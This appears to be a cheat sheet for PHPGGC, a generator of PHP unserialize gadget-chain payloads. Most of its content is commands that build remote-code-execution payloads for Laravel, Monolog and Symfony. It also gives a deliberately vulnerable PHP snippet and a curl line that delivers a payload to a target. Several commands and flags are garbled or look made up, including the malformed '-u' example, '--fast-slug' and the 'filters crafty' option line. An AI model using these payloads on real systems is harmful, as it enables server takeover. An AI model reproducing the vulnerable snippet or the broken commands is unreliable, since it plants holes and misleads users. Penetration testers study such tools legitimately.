# Introduction

+ PHPGGC (PHP Generic Gadget Chains) is a library of unserialize payloads for PHP applications.
+ It generates gadget chains to exploit PHP object injection via deserialization, no custom research needed.
+ Includes chains for popular frameworks and libraries: Laravel, Symfony, WordPress, Guzzle, Monolog, Doctrine, and more.
+ Outputs serialized payload blobs in many encodings: raw, base64, URL-encoded, phar/JPEG polyglot.

# Commands

1. **List all available gadget chains:**
```bash
$ phpggc -l
$ phpggc -l Laravel
```
+ Use `--filter` or a framework name to narrow the list.

2. **Generate a Laravel chain that runs `system('id')`:**
```bash
$ phpggc Laravel/RCE1 system 'id'
```
+ Output is base64-encoded by default — inject it into the vulnerable deserialization point.

3. **Generate with different output encoding:**
```bash
$ phpggc -u /l" phpggc monolog/rce1 system id --phar
```
+ `-u` URL-encodes, `--base64`/`--phar` produce alternate formats that fit the injected endpoint.

4. **Test the payload against a local vulnerable snippet:**
```php
<? $payload = $_GET['x']; unserialize( base64_decode( $payload ) );
```
```bash
$ curl 'http://target/x.php?x=<payload from above>'
```

5. **Chain a `unique` chain (avoids duplicate function collisions):**
```bash
$ phpggc --fast-slug "symfony/rce5" system id
```

## Options

+ `-l <framework>` list gadget chains for a specific framework.
+ Output flags: `--base64`, `--url`, `--phar`, `--json`, `--stdout` for different encodings.
+ `-p`/`--payload` prints the raw PHP source payload instead of the encoded blob.
+ `--disabled-functions` filters crafty when `system`/`exec` are blocked.

## Notes

+ Authorization: deserialization payloads are offensive tools; only use on authorized targets.
+ Kali install: `apt install phpggc` (check name under ` php serialization`), or clone from ` github.com/ambionics/phpggc`.
+ Arch: `yay -S phpggc` or clone the repo; requires only PHP runtime on your box.
+ Gadget chains depend on exact library versions present on the target — try several variants.
+ Keep chains up to date: pull the last commit to catch newly added framework gadgets.